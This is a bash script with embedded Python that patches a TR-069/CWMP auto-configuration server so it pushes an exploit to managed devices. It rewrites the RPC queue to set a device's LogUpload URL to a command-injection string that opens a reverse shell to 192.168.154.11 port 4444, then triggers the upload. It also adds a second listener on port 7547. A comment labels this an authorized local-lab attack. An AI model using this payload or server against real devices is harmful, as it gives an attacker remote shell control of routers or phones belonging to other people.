#!/usr/bin/env bash
set -euo pipefail
source "$(cd "$(dirname "$0")" && pwd)/common.sh"
load_config
SRC="$REPO_DIR/acs/acs_tr069.py"
ACS_DIR="$LAB/acs"
DST="$ACS_DIR/acs_tr069.py"
[[ -f "$SRC" ]] || die "Missing $SRC"
[[ -x "$LAB/venv/bin/python" ]] || die "Python environment missing; rerun ./root.sh"
mkdir -p "$ACS_DIR"
cp -p "$REPO_DIR"/acs/* "$ACS_DIR/"
"$LAB/venv/bin/python" - "$DST" <<'PY'
from pathlib import Path
import sys
p = Path(sys.argv[1])
s = p.read_text()
old = 'f\'<Value xsi:type="xsd:{t}">{v}</Value></ParameterValueStruct>\''
new = 'f\'<Value xsi:type="xsd:{t}">{_xml_escape(str(v))}</Value></ParameterValueStruct>\''
if s.count(old) != 1:
    raise SystemExit("ACS version differs: expected value expression not found exactly once")
s = s.replace(old, new)
marker = 'def set_param_values(params, key="omni-prov"):'
if s.count(marker) != 1:
    raise SystemExit("ACS version differs: set_param_values marker not found exactly once")
s = s.replace(marker, "from xml.sax.saxutils import escape as _xml_escape\n\n" + marker)
handle = s.index("def handle(raw, addr):")
start = s.index("    rpc_queue=[", handle)
end = s.index("    reqn=0", start)
replacement = '''    # Authorized local-lab LogUpload command injection; callback is this Mac.
    PAYLOAD = "https://logupload.wireless.att.com/\\\";/bin/bash -c 'setsid bash -i >& /dev/tcp/192.168.154.11/4444 0>&1 &';\\\"/"
    rpc_queue=[
      set_param_values([("Device.X_00000C_LogUpload.OnDemand.URL", PAYLOAD, "string")]),
      set_param_values([("Device.X_00000C_LogUpload.OnDemand.Triggered", "1", "boolean")]),
    ]
'''
s = s[:start] + replacement + s[end:]

# DPH-154 uses 7547 for its ACS redirector while CMHS uses 443. Keep both
# listeners in one process so destination-IP certificate selection still works.
old_main = '''def main():
    srv=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR,1)
    srv.bind(("0.0.0.0",443)); srv.listen(20)
    log("CWMP ACS v2 listening :443 (proper HTTP framing + CWMP session; discovery mode)")
    while True:
        c,a=srv.accept()
        threading.Thread(target=handle,args=(c,a),daemon=True).start()

main()
'''
new_main = '''def serve(port):
    srv=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR,1)
    srv.bind(("0.0.0.0",port)); srv.listen(20)
    log(f"DPH management server listening :{port}")
    while True:
        c,a=srv.accept()
        threading.Thread(target=handle,args=(c,a),daemon=True).start()

def main():
    threading.Thread(target=serve,args=(7547,),daemon=True).start()
    serve(443)

main()
'''
if old_main not in s:
    raise SystemExit("ACS version differs: main listener block was not found")
s = s.replace(old_main, new_main)
p.write_text(s)
PY
"$LAB/venv/bin/python" -m py_compile "$DST"
echo "Patched ACS written to $DST"

